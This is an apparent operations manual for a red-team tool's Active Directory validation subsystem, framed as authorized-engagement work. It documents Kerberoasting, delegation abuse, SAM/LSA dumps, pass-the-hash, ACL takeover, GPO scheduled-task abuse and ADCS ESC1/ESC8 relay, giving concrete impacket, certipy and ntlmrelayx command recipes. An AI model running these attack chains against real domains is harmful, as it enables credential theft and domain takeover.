# Validation Ops Manual

How to drive PurpleSploit's **validation subsystem** — the operator-driven Active
Directory engagement toolchain (`purplesploit.validation`, PLAN-003). It consumes
detection findings, offers per-issue opt-in validation with recommended-default +
overridable parameters, runs parameterized executors that encode proven
per-technique recipes, and emits `adlab.plan003.proof.v1` receipts that are graded
`proved` / `not-proved` / `inconclusive`.

This manual documents **every registered validation technique** (one section each),
plus the two run modes and the cross-cutting rules (secret handling, mutating
rollback, destructive gate, capability chaining). It is grounded in the code under
`python/purplesploit/validation/`; where a command or behaviour could not be
confirmed from code it is flagged with a `VERIFY` marker.

> Scope: this is for **authorized** engagements / labs only. The recipes were
> proven against the GOAD lab; nothing here is GOAD-specific. See
> [`docs/DISCLAIMER.md`](../DISCLAIMER.md).

---

## 1. Core model

- **Detection in, proof out.** A technique executor encodes one proven recipe as a
  *parameterized* chain of steps, records a **non-secret terminal predicate**, runs
  a **verified rollback** if it mutated AD, and returns an artifact that
  `validation/proof.py` turns into a strict `proof.v1` receipt.
- **`exit 0` is never proof.** Each step's `ok` is decided by a predicate over the
  tool's *output*, not its return code. A missing terminal fact yields a receipt
  the scorer reads as not-proved / inconclusive — never a fabricated proof.
- **Recommended default + override.** Wherever a technique needs an input (a new
  principal, an escalation target, an SPN, a share), the framework proposes a
  concrete default derived from your own inputs, and you may override any of it
  (`--param KEY=VALUE`).
- **Verified vs. unverified recipe.** Each executor declares `verified_recipe`.
  `True` = proven end-to-end in-lab. `False` = **recipe-known, not lab-proven**; it
  ships honest with UNVERIFIED tool-output markers and will report
  not-proved/inconclusive rather than invent a result. The interactive prompt shows
  `UNVERIFIED recipe` for these.
- **Authorization gate.** Mutating ops are gated. With `--unauthorized` the gate
  denies and executors **fail closed** (incomplete receipt, scored
  `inconclusive`/`gate_denied`) — they never work around a denial.

### Terminal-fact vocabulary

Every receipt asserts at most one terminal fact from this controlled set
(`proof.TERMINAL_KINDS`):

`authn_success` · `secret_recovered` · `rbcd_access` · `cert_issued_and_used` ·
`file_write_readback` · `replication_dump` · `share_inventory`

### Secret handling (applies to every technique)

- Recovered credential / hash / key / cert / ticket material is **dropped** from
  the receipt by `proof.scrub()` (any field whose name carries a secret marker is
  removed). The receipt holds vulnerable-entity identities + non-secret predicates
  only.
- Secret-bearing tokens in any stored/previewed command line are masked by
  `redact_argv()` (passwords, `-hashes`, `-H`, `-aesKey`, `user%password`,
  `domain/user:password`).
- In a composed chain, secret products (ccache paths, NT hashes, AES keys,
  looted passwords) are threaded **in-memory only** and never written into a
  report.

---

## 2. Invoking the CLI

The validation CLI is available from the main operator command. The installed
`purplesploit-validate` entry point and Python module call are equivalent:

```bash
purplesploit validate <mode> [options]
purplesploit-validate <mode> [options]
python -m purplesploit.validation.cli <mode> [options]
```

With no subcommand the parser defaults to `pipeline`.

Inside the interactive PurpleSploit console, prefix the same command with
`validate`. This calls the validation CLI directly, so its scope, approvals,
receipts, proof-only cleanup, and retained-access choices are identical:

```text
validate ioc
validate creds add --domain example.test --user analyst --output ./engagement
validate autopwn --domain example.test --dc-ip dc.example.test \
  --scope-domain example.test --scope dc.example.test --output ./engagement \
  --as-cred analyst@example.test --execute --review-hops
```

The console stores `validate [redacted]` in command history because validation
arguments can include private credential values and paths. The `validate`
command keeps the console open after validation help, input errors, and failed
runs.

| Mode | Subcommand | What it does |
|------|------------|--------------|
| Enumeration pipeline | `pipeline` | enumerate findings (aranum) → plan → confirm → execute → score |
| Individual run | `run <TECHNIQUE>` | dispatch exactly one technique against an operator-supplied target |
| Composable chain | `chain` | compose a capability path toward a goal state from several edges |
| Discovery | `discover` | probe registered techniques against the active identity and scope |
| Recursive chain | `autopwn` | plan a fenced route or execute the gated scan → gain → rescan loop |
| Credential store | `creds list` / `creds clear` | inspect metadata or clear stored credentials |

### Shared options (all modes)

```
--domain DOMAIN            (required) AD domain FQDN
--dc-ip DC_IP              (required) domain controller IP
--user USER                principal (NORTH\joe, joe@north.local, or joe)
--password PASSWORD        cleartext password
--hash HASH                NTLM hash (LM:NT or :NT)
--aes-key AES_KEY          Kerberos AES key
--target TARGET            extra target host (repeatable; see per-technique meaning in `run`)
--output ./validation-run  output dir for receipts / ccache / chain report
--aranum-bin aranum        detection tool binary (pipeline)
--nmap FILE                nmap output fed to `aranum run -i` (pipeline; required unless --findings-json)
--findings-json FILE       pre-existing aranum findings.json (skip enumeration)
--score-proof 'ARGV'       argv that runs adlab.score_proof (omit -> receipts only, no scoring)
--proof-truth FILE         adlab.plan003.proof-truth.v1 facet JSON (scoring truth)
--host-alias RAW=HOSTID    identity mapping for scoring (repeatable), e.g. 10.0.0.10=dc01
--unauthorized             mark engagement NOT authorized (gates deny -> fail closed)
--yes                      accept recommended defaults non-interactively (implemented + verified only)
--allow-destructive        pre-authorize destructive ops for a NON-INTERACTIVE (--yes) run (see §4)
--timeout 300              per-tool timeout (seconds)
--json                     force the raw JSON receipt (the default when piped)
--human                    force the readable summary (the default on a terminal)
--forge-key-file FILE      file holding the hex signing key for T4 ticket forging (see §8)
--forge-key-kind {aes,nt}  how to pass the forge key to ticketer (default aes)
--forge-key-nt-file FILE   file holding the krbtgt NT hash (Sapphire needs both AES and NT)
```

**Credentials.** The authenticated techniques read `--user` plus one of
`--password` / `--hash` / `--aes-key`. When more than one is supplied the method
precedence is hash → aes-key → password. A chain that needs credentials checks them
and fails closed if absent.

**Output & progress.** Every command prints a **readable summary on a terminal** and
the **raw proof JSON when piped/redirected** (so `| jq`, `> file`, CI, and tests are
unchanged). Force either with `--json` / `--human`. Long runs show a spinner + elapsed
time on **stderr** (stdout stays clean). Errors render as a plain sentence + remediation
with the non-secret code in parentheses. Full detail:
[CLI output & feedback](../CLI-OUTPUT-AND-FEEDBACK.md).

### Individual run

```bash
python -m purplesploit.validation.cli run <TECHNIQUE> \
  --domain <d> --dc-ip <ip> --user <u> --password <p> \
  [--target <T>] [--param KEY=VALUE ...] [--yes]
```

- `<TECHNIQUE>` is case-insensitive and must be one of the registered techniques
  (§5–§9).
- `--target` sets the technique's **primary target parameter** (the mapping differs
  per technique — see each section's "run" line; e.g. for `RBCD` it fills
  `delegate_to`, for `KERBEROAST` it fills `principal`).
- `--param KEY=VALUE` overrides any parameter from that technique's `param_specs`.
  Unknown keys and missing required params are rejected **before** any tool runs.
- At most one `--target` is accepted in `run` mode.

### Composable chain

```bash
python -m purplesploit.validation.cli chain \
  --domain <d> --dc-ip <ip> --user <u> --password <p> \
  --goal <STATE> [--allow-crack] [--allow-destructive] \
  [--map TECH=TARGET ...] [--param TECH.KEY=VALUE ...]
```

- `--goal` is a capability **state** (default `S_DA`). Valid base states:
  `S0_user_creds`, `dc_tgt`, `da_creds`, `krbtgt`, `S_DA`, `S_coerced_auth`,
  `S_computer_control`, `S_rbcd_write`, `S_impersonation_tgt`, `S_acl_control`,
  `S_acl_cred`, `S_persistence`, `S_looted_creds` (plus parameterized forms like
  `cred:<host>` / `control:<host>`).
- `--map TECH=TARGET` binds an edge's target; `--param TECH.KEY=VALUE` sets a
  per-edge parameter (e.g. `--param WRITE-DACL.trustee=operator`).
- All bindings are validated **before any mutation**. `DCSYNC` gets an explicit DC
  binding by default.
- Only **capability-annotated** edges (those with both `pre` and `eff`) participate
  in a composed path; destructive edges require `--allow-destructive`, crack-dependent
  edges require `--allow-crack`. The eleven non-annotated techniques (RBCD,
  KERBEROAST, ASREP, LAPS, CONSTRAINED-DELEG-PT, OPENSHARES-WRITE, SHADOW-CREDS,
  ADCS-ESC1, COERCION, NTLM-RELAY, UNCONSTRAINED-DELEG) are **run/pipeline only**.

### Exit codes

- Scored run/pipeline: `0` proved, `1` not-proved, `2` inconclusive.
- Unscored `run` (no `--score-proof`): `0` if the receipt is `complete`, else `1`.
- `chain`: `0` if the goal was reached, else `1`.
- Input error (`2`): bad parameter / unknown goal / unknown technique.

---

## 3. Mutating techniques & rollback

A technique with `mutating=True` changes AD and carries a **verified rollback**: it
undoes its change and then positively confirms the undo (e.g. an ACE removed *and*
read back absent). The receipt's `mutation` block records
`{applied, rollback:{performed, method, verified}}`. When run as a composable
*front*, a mutating edge DEFERS its rollback to chain teardown so downstream edges
can consume the key material; the engine requires `verified` before it calls a
chain "clean".

## 4. Destructive techniques & the confirmation gate

A technique with `destructive=True` is **irreversible and/or executes code on a live
host** (FORCE-CHANGE-PASSWORD, GENERIC-ALL, GPO-ABUSE). It is gated twice:

1. **Static engine filter** — a destructive edge is excluded from a composed chain
   search unless `--allow-destructive`.
2. **Per-call runtime gate** — at the moment the destructive op would fire:
   - *Interactive run:* a loud warning + a prompt requiring an exact `yes`
     (fail-closed on EOF).
   - *Non-interactive run (`--yes`):* proceeds only if `--allow-destructive` is set;
     otherwise it refuses. Never a silent bypass — the warning always prints.

---

## 5. Kerberos roasting & cracking

### KERBEROAST (class `kerberoast`, terminal `authn_success`, non-mutating, verified)

Requests a service ticket for a roastable SPN account, cracks the `$krb5tgs$` hash
offline, and re-authenticates as that account — the successful login is the proof.

- **Recipe:** `#66146 KERBEROAST = impacket-GetUserSPNs -request -> $krb5tgs$ -> hashcat -m 13100 rockyou -> reauth nxc smb (PROVED jon.snow)`
- **Prerequisites:** any domain user creds (`--user` + password/hash/aes-key). Read-only. Offline cracking is opt-in.
- **Run:** `--target` → `principal`.
  ```bash
  python -m purplesploit.validation.cli run KERBEROAST \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <roastable_account>
  ```
  Params: `principal`, `wordlist` (default Kali rockyou), `reauth_target` (default DC).
- **Receipt:** `authn_success` with a login-as-`principal` predicate. The cracked password never enters the receipt.

### ASREP (class `asrep`, terminal `authn_success`, non-mutating, verified)

Roasts an account with Kerberos pre-auth disabled, cracks the AS-REP hash offline,
re-authenticates.

- **Recipe:** `#66146 ASREP = impacket-GetNPUsers -request -> hashcat -m 18200 -> reauth (PROVED brandon.stark + missandei)`
- **Prerequisites:** domain context; the target account must have "do not require
  pre-auth" set. Read-only.
- **Run:** `--target` → `principal`. Params: `principal`, `wordlist`, `reauth_target`.
  ```bash
  python -m purplesploit.validation.cli run ASREP \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <preauth_disabled_user>
  ```
- **Receipt:** `authn_success`. Cracked secret stays out of the receipt.

### TARGETED-KERBEROAST (class `acl`, terminal `authn_success`, mutating, verified)

Uses an already-held `GenericAll`/`GenericWrite` ACE over a victim to **write an SPN**
onto it, Kerberoast it, crack offline, and re-authenticate; then rolls back the SPN.

- **Recipe:** `T3 TARGETED-KERBEROAST = dacledit read (confirm precondition GenericAll/GenericWrite) ; bloodyAD set object servicePrincipalName ; impacket-GetUserSPNs -request -> $krb5tgs$ ; gate offline_crack ; hashcat -m 13100 ; nxc smb reauth (= the terminal) ; ROLLBACK: clear SPN + positive_absence readback`
- **Prerequisites:** domain creds + a confirmed write-ACE over the victim. **Mutating** — writes then clears a `servicePrincipalName`; rollback verified by positive-absence read-back.
- **Run:** `--target` → `victim`. Params: `victim`, `spn` (default `http/<victim>`), `wordlist`, `reauth_target`.
  ```bash
  python -m purplesploit.validation.cli run TARGETED-KERBEROAST \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <victim_principal>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_cred}`.
- **Receipt:** `authn_success`; `mutation.rollback.verified=true`.

---

## 6. Delegation abuse (S4U)

### RBCD (class `delegation`, terminal `rbcd_access`, mutating, verified)

Creates a controlled computer account, writes resource-based constrained delegation
on the victim, requests an S4U impersonation ticket, and uses it — then flushes the
RBCD and deletes the computer.

- **Recipe:** `#66146 RBCD = addcomputer ; rbcd -action write ; getST -spn cifs/<victim> -impersonate <principal> ; nxc smb -k ; ROLLBACK rbcd flush + addcomputer -delete`
- **Prerequisites:** domain creds able to create a computer (MachineAccountQuota > 0) and write the victim's `msDS-AllowedToActOnBehalfOfOtherIdentity`. **Mutating** — creates a computer + writes RBCD; rollback flushes the SD and deletes the computer.
- **Run:** `--target` → `delegate_to` (use the **hostname**, not an IP, so `computer$` resolves). Params: `new_computer` (default `<user>_cmp_delegation`), `delegate_to`, `impersonate` (default `Administrator`), `target_spn` (default `cifs/<victim>`).
  ```bash
  python -m purplesploit.validation.cli run RBCD \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <victim_host>
  ```
- **Receipt:** `rbcd_access` (ticket-backed access proven); `mutation.rollback.verified=true`.

### CONSTRAINED-DELEG-PT (class `delegation`, terminal `authn_success`, non-mutating, verified)

Uses an existing constrained-delegation principal (holds `msDS-AllowedToDelegateTo`)
to request an S4U ticket impersonating a high-value principal, then accesses the
target with it. Non-mutating — it exercises an existing delegation, it does not
create one.

- **Recipe:** `#66146 CONSTRAINED-DELEG-PT = impacket-getST -spn <allowed_spn> -impersonate <HVT> <dom>/<deleg>:<pw> (unset KRB5CCNAME) -> nxc smb <t> -k --use-kcache (PROVED jon.snow -> Administrator)`
- **Prerequisites:** creds for the delegation-enabled principal; the requested SPN must be in its `msDS-AllowedToDelegateTo`. Read-only.
- **Run:** `--target` → `target_host`. Params: `deleg_principal` (default `--user`), `impersonate` (default `Administrator`), `target_spn` (default `cifs/<host>`), `target_host`.
  ```bash
  python -m purplesploit.validation.cli run CONSTRAINED-DELEG-PT \
    --domain <d> --dc-ip <ip> --user <deleg> --password <p> --target <target_host>
  ```
- **Receipt:** `authn_success` as the impersonated principal.

### UNCONSTRAINED-DELEG (class `delegation`, terminal `replication_dump`, non-mutating, **verified recipe**)

On a controlled unconstrained-delegation host, runs a TGT-capture listener, coerces
a DC to authenticate, captures its machine-account ccache, and DCSyncs with it.

- **Recipe:** `#66146 C5 UNCONSTRAINED-DELEG = start krbrelayx with the controlled service key ; coerce <victim_dc> -> capture its TGT ; secretsdump -k -no-pass DCSync (live recipe verified)`
- **Prerequisites:** a controlled unconstrained-delegation account with an SPN matching the callback DNS name, its NT hash, and a coercible DC. The callback name must resolve to the listener IP. `krbrelayx` and `klist` must be installed in the execution environment. Read-only (DCSync is a read). The [owned-lab live review](../reviews/IOC25-UNCONSTRAINED-DELEG-LIVE-30NOV2026.md) records the successful CLI proof and independent score.
- **Run:** `--target` → `victim_dc`. Set `--user` and `--hash` to the controlled service account. Params: `victim_dc`, required `unconstrained_host` (SPN callback DNS name), optional `listener_host` (local bind IP; otherwise the route to the DC), `method` (`auto`/`petitpotam`/`printerbug`/`dfscoerce`).
  ```bash
  python -m purplesploit.validation.cli run UNCONSTRAINED-DELEG \
    --domain <d> --dc-ip <ip> --user <controlled_service_account> \
    --hash <service_account_nt_hash> --target <victim_dc> \
    --param unconstrained_host=<spn_callback_dns_name>
  ```
- **Receipt:** `replication_dump` only after a fresh ccache contains the coerced DC's TGT and DCSync returns a complete krbtgt hash. Captured ccache and secrets stay out of the receipt; the temporary cache is removed after the run.

---

## 7. Credential exposure

### SAM-DUMP (class `credential_access`, terminal `secret_recovered`, non-mutating, verified)

Reads local SAM hashes from a member host where the current identity has local
administrator rights. A separate SMB login tests the RID-500 hash before that
credential is marked usable in a chain. Other recovered account hashes remain
private and are not marked authenticated. The public receipt records only the
account count and whether the local Administrator login succeeded.

- **Run:** `--target` selects `target_host`.
  ```bash
  python -m purplesploit.validation.cli run SAM-DUMP \
    --domain <d> --dc-ip <ip> --user <admin_user> --password <p> \
    --target <member_host>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_looted_creds,S_nt_hash_creds}`
  plus host-qualified NT-hash credentials. A successful RID-500 login also
  produces `local_admin:<host>`. The `S_nt_hash_creds` edge carries only the
  independently authenticated RID-500 hash.
- **GOAD proof:** the ESSOS admin identity read four SAM hashes on `braavos`
  (`srv03`); the recovered local Administrator hash authenticated over SMB with
  admin rights.

### LSA-DUMP (class `credential_access`, terminal `secret_recovered`, non-mutating, verified)

Reads LSA secrets from a member host where the current identity has local
administrator rights. This edge extracts service account cleartext passwords
and the member computer's NT hash, then checks each through a separate SMB
login. Only authenticated credentials are usable in a chain. Cached DCC2
hashes, DPAPI keys, raw service blobs, and machine Kerberos keys remain outside
this edge's typed credential output; the Orange Cyberdefense subject is
therefore marked **PARTIAL**.

- **Run:** `--target` selects `target_host`.
  ```bash
  python -m purplesploit.validation.cli run LSA-DUMP \
    --domain <d> --dc-ip <ip> --user <admin_user> --password <p> \
    --target <member_host>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_looted_creds,S_nt_hash_creds}`
  with verified password and NT-hash credentials. The hash edge carries only
  an independently authenticated NT hash. A proved `local_admin:<host>` from
  PASS-THE-HASH can also authorize an LSA read on that same host; the engine
  threads the local hash without changing its host scope. The same host-bound
  handoff works from SAM-DUMP's separately authenticated RID-500 hash.
- **GOAD proof:** `braavos` (`srv03`) yielded a service account password and
  member computer NT hash. Both authenticated independently over SMB. The
  receipt records counts only; the NetExec workspace is removed after use.

### PASS-THE-HASH (class `lateral_movement`, terminal `authn_success`, non-mutating, verified)

Authenticates to SMB with an NT hash supplied by the operator or an upstream
credential recovery edge. A matching `\[+\]` login proves authentication;
`Pwn3d!` additionally proves local administrator access on the selected host.
The executor emits a typed, host-scoped admin credential only after that
marker. A domain-account hash remains domain scoped; a local-account hash is
restricted to the proved member. The local admin product can authorize a
subsequent SAM or LSA read on that same member. NetExec's credential database
stays in a temporary workspace.

- **Run:** `--target` selects `target_host`; supply `--hash` and the account.
  ```bash
  python -m purplesploit.validation.cli run PASS-THE-HASH \
    --domain <d> --dc-ip <ip> --user <account> --hash <hash> \
    --target <member_host>
  ```
- **Chain edge:** `pre={S_nt_hash_creds}` → `eff={local_admin:<host>}` when
  the recovered hash authenticates with local administrator rights.
- **GOAD proof:** `SAM-DUMP → PASS-THE-HASH` on ESSOS `braavos` recovered the
  local Administrator hash, reauthenticated it in a separate NetExec call,
  then authenticated it again through this edge. The chain reached host admin
  with a secret-free public report.

### GMSA-READ (class `credential_access`, terminal `secret_recovered`, non-mutating, verified)

Reads a gMSA managed-password NT hash through NetExec LDAP under an identity
authorized by `msDS-GroupMSAMembership`. The hash stays in the private credential
channel and can become the next chain identity only after a separate LDAP login
confirms it. A separate read-only probe checks the active identity's entitlement;
it never places the hash in a public result. NetExec's workspace is temporary.

- **Run:** `--target` selects `dc_host` (default `--dc-ip`); optional
  `--param gmsa_account=<name>` restricts the account.
  ```bash
  python -m purplesploit.validation.cli run GMSA-READ \
    --domain <d> --dc-ip <ip> --user <entitled_user> --password <p> \
    --param gmsa_account=<name>
  ```
- **Chain edge:** `pre={S0_user_creds,S_nt_hash_creds}` →
  `eff={S_looted_creds,S_nt_hash_creds,S_gmsa_creds}` only for a separately
  authenticated managed-password hash. An LSA-recovered machine hash can feed
  this LDAP read when its account has the required gMSA permission.
- **GOAD proof:** `braavos$` read `gmsaDragon$` on `dc03`; the recovered hash
  authenticated over LDAP. This read-only proof started with an already entitled
  machine identity.

### LAPS (class `laps`, terminal `authn_success`, non-mutating, verified fixture)

Reads a member host's LAPS-managed local-admin password, then logs in with it.

- **Recipe:** `LAPS = impacket-GetLAPSPassword -computer <short AD name> -> local-admin login`. The ordinary CLI completed this path on a disposable owned-lab fixture, and the independent scorer marked it `proved`.
- **Prerequisites:** domain creds with permission to read the host's LAPS attribute, and a LAPS password that matches a local administrator account. Read-only technique. `verified_recipe=True` for the controlled fixture; the untouched lab password was not a working local login.
- **Run:** `--target` → `target_host`. Params: `target_host`, `computer_name` (short AD name derived from a hostname; supply it when targeting an IP), `local_admin` (default `administrator`).
  ```bash
  python -m purplesploit.validation.cli run LAPS \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <member_host>
  ```
- **Receipt:** `authn_success` requires NXC's confirmed local-administrator marker. Guest fallback is not proof. The LAPS password is scrubbed.
- **Handoff:** the recovered password was placed in the private credential store and authenticated again in a separate local SMB login. The fixture restored the original AD attribute and removed its disposable local account and administrator membership.

### SHADOW-CREDS (class `shadow_creds`, terminal `secret_recovered`, mutating, verified)

Adds a Key Credential (`msDS-KeyCredentialLink`) to a victim account, PKINITs to
recover the account's NT hash, then auto-restores the attribute.

- **Recipe:** `#66146 SHADOW-CREDS = certipy-ad shadow auto -account <victim$> (add msDS-KeyCredentialLink -> PKINIT -> NT hash -> auto-restore) (PROVED braavos$)`
- **Prerequisites:** domain creds with write over the victim's `msDS-KeyCredentialLink`. **Mutating** — `certipy shadow auto` adds then auto-restores the link.
- **Run:** `--target` → `account` (defaults to the finding host's computer account `<shortname>$`; override for a user account). Param: `account`.
  ```bash
  python -m purplesploit.validation.cli run SHADOW-CREDS \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target '<victim$>'
  ```
- **Receipt:** `secret_recovered` (a secret was recovered via PKINIT); the recovered NT hash is scrubbed.

---

## 8. ACL / object takeover (T3)

All seven ACL techniques begin by confirming the **precondition ACE** with
`impacket-dacledit -action read` before any write, and (where mutating) end with a
verified rollback. Each needs an already-held control right over the target object.

### WRITE-DACL (class `acl`, terminal `file_write_readback`, mutating, verified)

Rewrites the target object's DACL to grant yourself a right; the positive read-back
of the new ACE is the terminal. Rolls the ACE back.

- **Recipe:** `T3 WRITE-DACL = impacket-dacledit -action read (confirm precondition WriteDacl/FullControl/GenericAll) ; -action write -ace-type grant -rights <rights> -principal <trustee> ; -action read (POSITIVE readback = the terminal) ; ROLLBACK -action remove + read-back`
- **Prerequisites:** domain creds + a held `WriteDacl`/`FullControl`/`GenericAll` ACE over the target. **Mutating**, rollback verified.
- **Run:** `--target` → `target`. Params: `target`, `trustee` (default `--user`), `rights` (default `FullControl`; choices `FullControl`/`GenericAll`).
  ```bash
  python -m purplesploit.validation.cli run WRITE-DACL \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <ad_object>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_control}`.

### WRITE-OWNER (class `acl`, terminal `file_write_readback`, mutating, verified)

Takes ownership of the target, then grants itself FullControl via a new ACE; rolls
back both the ACE and the original owner, both verified.

- **Recipe:** `T3 WRITE-OWNER = dacledit read (confirm precondition WriteOwner/FullControl/GenericAll) ; owneredit read (capture baseline owner) ; owneredit write -new-owner <trustee> ; dacledit write -rights FullControl -principal <trustee> ; dacledit read (POSITIVE readback = the terminal) ; ROLLBACK: remove ACE + restore original owner, BOTH verified`
- **Prerequisites:** domain creds + a held `WriteOwner`/`FullControl`/`GenericAll` ACE. **Mutating**, two-part verified rollback.
- **Run:** `--target` → `target`. Params: `target`, `trustee` (default `--user`).
  ```bash
  python -m purplesploit.validation.cli run WRITE-OWNER \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <ad_object>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_control}`.

### ADD-MEMBER / ADD-SELF (class `acl`, terminal `file_write_readback`, mutating, verified)

Adds a principal (default: yourself — ADD-SELF) to a group you hold a membership-write
right over; the `memberOf` read-back is the terminal. Rolls back the membership.

- **Recipe:** `T3 ADD-MEMBER/ADD-SELF = dacledit read (confirm precondition Self-Membership/GenericWrite/GenericAll over the GROUP) ; bloodyAD add groupMember ; nxc ldap --query memberOf (POSITIVE readback = the terminal) ; ROLLBACK: remove groupMember + positive_absence readback`
- **Prerequisites:** domain creds + a held Self-Membership/`GenericWrite`/`GenericAll` ACE over the group. **Mutating**, rollback verified.
- **Run:** `--target` → `group`. Params: `group`, `member` (default `--user`).
  ```bash
  python -m purplesploit.validation.cli run ADD-MEMBER \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <group> \
    --param member=<principal>
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_control}`.

### FORCE-CHANGE-PASSWORD (class `acl`, terminal `authn_success`, mutating, **destructive**, verified)

Resets the victim's password using a `User-Force-Change-Password` right, then logs in
as them. **Irreversible — the original password cannot be restored.**

- **Recipe:** `T3 FORCE-CHANGE-PASSWORD = dacledit read (confirm precondition User-Force-Change-Password/GenericAll) ; DESTRUCTIVE-CONFIRM gate ; bloodyAD set password ; nxc smb reauth (= the terminal) ; ROLLBACK: deliberately NONE, by design`
- **Prerequisites:** domain creds + the force-change-password right (or `GenericAll`). **Destructive** — passes the §4 confirmation gate; **rollback is deliberately NONE**.
- **Run:** `--target` → `victim`. Param: `victim`. Non-interactive runs need `--allow-destructive`.
  ```bash
  python -m purplesploit.validation.cli run FORCE-CHANGE-PASSWORD \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <victim> \
    --yes --allow-destructive
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_cred}` (needs `--allow-destructive`).
- **Receipt:** `authn_success`; the new password is scrubbed.

### GENERIC-ALL (class `acl`, terminal varies, mutating, **destructive**, verified)

With a confirmed `GenericAll`/`GenericWrite` ACE, exercises one already-proven pivot
recipe. The terminal kind follows the pivot.

- **Recipe:** `T3 GENERIC-ALL = dacledit read (confirm precondition GenericAll/GenericWrite) ; pivot in {reset_password, spn_kerberoast, shadow_creds, rbcd} -- each pivot reuses an already-proven T3/T1b/FULL recipe shape`
- **Pivots & terminal:** `shadow_creds` → `secret_recovered` (default; the only non-destructive, crack-free pivot), `reset_password` → `authn_success` (destructive, no rollback), `spn_kerberoast` → `authn_success` (roast+crack, rolls back), `rbcd` → `rbcd_access` (S4U, rolls back).
- **Prerequisites:** domain creds + a confirmed `GenericAll`/`GenericWrite` ACE over the target. Class-level **destructive** (conservative, because the `reset_password` pivot is irreversible); the per-call gate still fires only on a destructive pivot.
- **Run:** `--target` → `target`. Params: `target`, `pivot` (default `shadow_creds`; choices `reset_password`/`spn_kerberoast`/`shadow_creds`/`rbcd`), `new_computer` (`rbcd` pivot), `impersonate` (`rbcd` pivot), `spn` (`spn_kerberoast` pivot), `wordlist` (`spn_kerberoast` pivot).
  ```bash
  python -m purplesploit.validation.cli run GENERIC-ALL \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <object> \
    --param pivot=shadow_creds
  ```
- **Chain edge:** `pre={S0_user_creds, S_acl_control}` → `eff={S_acl_cred, S_impersonation_tgt}` (accepts a threaded control grant; needs `--allow-destructive`).

### GPO-ABUSE (class `acl`, terminal `file_write_readback`, mutating, **destructive**, **unverified**)

With `GenericAll`/`GenericWrite` over a GPO object, deploys an immediate SYSTEM-context
scheduled task to the GPO's linked computers (a harmless uniquely-marked proof
command), confirms the write by read-back, bumps `versionNumber`, and (if a linked
host is given) best-effort confirms execution. Byte-identical restore on rollback,
with `versionNumber` only ever bumped forward (never decremented).

- **Recipe:** `T3 GPO-ABUSE = dacledit read (confirm precondition GenericAll/GenericWrite over the GPO AD object) ; DESTRUCTIVE-CONFIRM gate ; nxc --get-file baseline ScheduledTasks.xml ; nxc --put-file malicious immediate SYSTEM task ; nxc --get-file readback = task write confirmed ; bloodyAD bump versionNumber ; best-effort exercise poll if linked_host given ; ROLLBACK byte-identical restore + versionNumber bumped forward again (monotonic, never decremented)`
- **Prerequisites:** domain creds + `GenericAll`/`GenericWrite` over the GPO object. **Destructive** (code-exec side effect) — §4 gate applies. `verified_recipe=False`, the most unverified of the ACL set.
- **Run:** `--target` → `gpo_guid`. Params: `gpo_guid`, `dc_host` (default DC), `linked_host` (optional — narrower proof without it: task write + versionNumber bump only).
  ```bash
  python -m purplesploit.validation.cli run GPO-ABUSE \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <gpo_guid> \
    --yes --allow-destructive
  ```
- **Chain edge:** `pre={S0_user_creds}` → `eff={S_acl_control}` (needs `--allow-destructive`).

---

## 9. AD CS (certificate abuse)

### ADCS-ESC1 (class `adcs`, terminal `cert_issued_and_used`, mutating, verified)

Requests a certificate on a vulnerable ESC1 template with a high-value principal in
the SAN/UPN, PKINITs with the issued PFX to get a TGT + NT hash, and uses it.

- **Recipe:** `#66146 C1 ADCS-ESC1 = certipy-ad req -template <ESC1> -upn <impersonate>@<dom> -ca <CA> -target <cahost> [-ldap-scheme ldap] (issue pfx+serial) ; certipy-ad auth -pfx -> PKINIT TGT+NThash ; nxc smb -k ; ROLLBACK destroy issued .pfx/.ccache key material (certipy has no revoke; #66157) (PROVED essos ESSOS-CA)`
- **Prerequisites:** domain creds with enroll rights on the ESC1 template. **Mutating** (a cert is issued) — rollback destroys the issued key material (certipy has no revoke; CA-DB Certificate Hold is a follow-up).
- **Run:** `--target` → `ca_host`. Params: `template` (default `ESC1`), `ca`, `ca_host`, `impersonate` (default `Administrator`), `target_host`, `ldap_scheme` (`''`/`ldap`/`ldaps` — force plain `ldap` for a Win2016 CA whose LDAPS resets).
  ```bash
  python -m purplesploit.validation.cli run ADCS-ESC1 \
    --domain <d> --dc-ip <ip> --user <u> --password <p> --target <ca_host> \
    --param ca=<CA_NAME> --param template=<ESC1_TEMPLATE>
  ```
- **Receipt:** `cert_issued_and_used`; PFX / NT hash scrubbed.

### ESC8 (class `adcs`, terminal `cert_issued_and_used`, mutating, **GOAD verified**)

Coerce → relay → CA (HTTP Web-Enrollment). Starts an `ntlmrelayx --adcs` listener
against `certsrv/certfnsh.asp`, coerces a privileged machine, relays its auth to get
a DC/machine certificate, then PKINITs. Shares the listener chassis with COERCION /
NTLM-RELAY.

- **Recipe:** `ntlmrelayx -t http://<ca_host>/certsrv/certfnsh.asp --adcs --template DomainController ; coerce <victim_dc> ; PKINIT with the issued pfx ; destroy key material`.
- **Prerequisites:** domain creds; a coercible privileged machine; CA Web-Enrollment reachable without EPA. **Mutating** (cert issued) — rollback destroys key material. `verified_recipe=True` after GOAD proof.
